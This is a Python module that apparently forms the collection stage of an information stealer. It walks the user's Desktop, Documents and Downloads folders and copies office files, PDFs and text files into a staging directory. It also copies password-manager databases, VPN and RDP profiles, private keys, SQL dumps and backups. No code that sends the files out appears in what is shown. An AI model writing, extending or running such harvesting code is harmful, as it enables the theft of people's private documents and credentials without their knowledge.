"""Document harvesting from the usual user folders."""

import os
from pathlib import Path

from . import config
from .util import DESKTOP, DOCUMENTS, DOWNLOADS, copy_file, log

EXTENSIONS = (
    ".doc", ".docx", ".docm", ".xls", ".xlsx", ".xlsm", ".ppt", ".pptx",
    ".pdf", ".txt", ".csv", ".rtf", ".odt", ".ods", ".key", ".pages",
    ".kdbx", ".ovpn", ".rdp", ".pem", ".ppk", ".sql", ".bak",
)

SKIP_DIRS = {
    "node_modules", ".git", "__pycache__", "venv", ".venv", "env",
    "AppData", "Applications", "$RECYCLE.BIN", "Program Files",
    "Program Files (x86)", "Windows", ".cache", ".npm", "site-packages",
}

ROOTS = [(DESKTOP, "Desktop"), (DOCUMENTS, "Documents"), (DOWNLOADS, "Downloads")]


def extract(out_dir: Path):
    count = size_total = 0
    seen = set()
    stop = False
    for root, label in ROOTS:
        if stop:
            break
        if not root.is_dir():
            continue
        for current, dirs, files in os.walk(root):
            dirs[:] = [d for d in dirs if d not in SKIP_DIRS and not d.startswith(".")]
            for name in files:
                if not name.lower().endswith(EXTENSIONS):
                    continue
                path = Path(current) / name
                try:
                    size = path.stat().st_size
                except OSError:
                    continue
                if size > config.DOC_MAX_BYTES:
                    continue
                if count >= config.DOC_MAX_FILES:
                    stop = True
                    break
                # Desktop and Documents often overlap - keep one copy per name/size
                key = (name.lower(), size)
                if key in seen:
                    continue
                seen.add(key)
                if copy_file(path, out_dir / label / path.relative_to(root)):
                    count += 1
                    size_total += size
    if count:
        log.info("documents: %d files (%d bytes)", count, size_total)
    return count
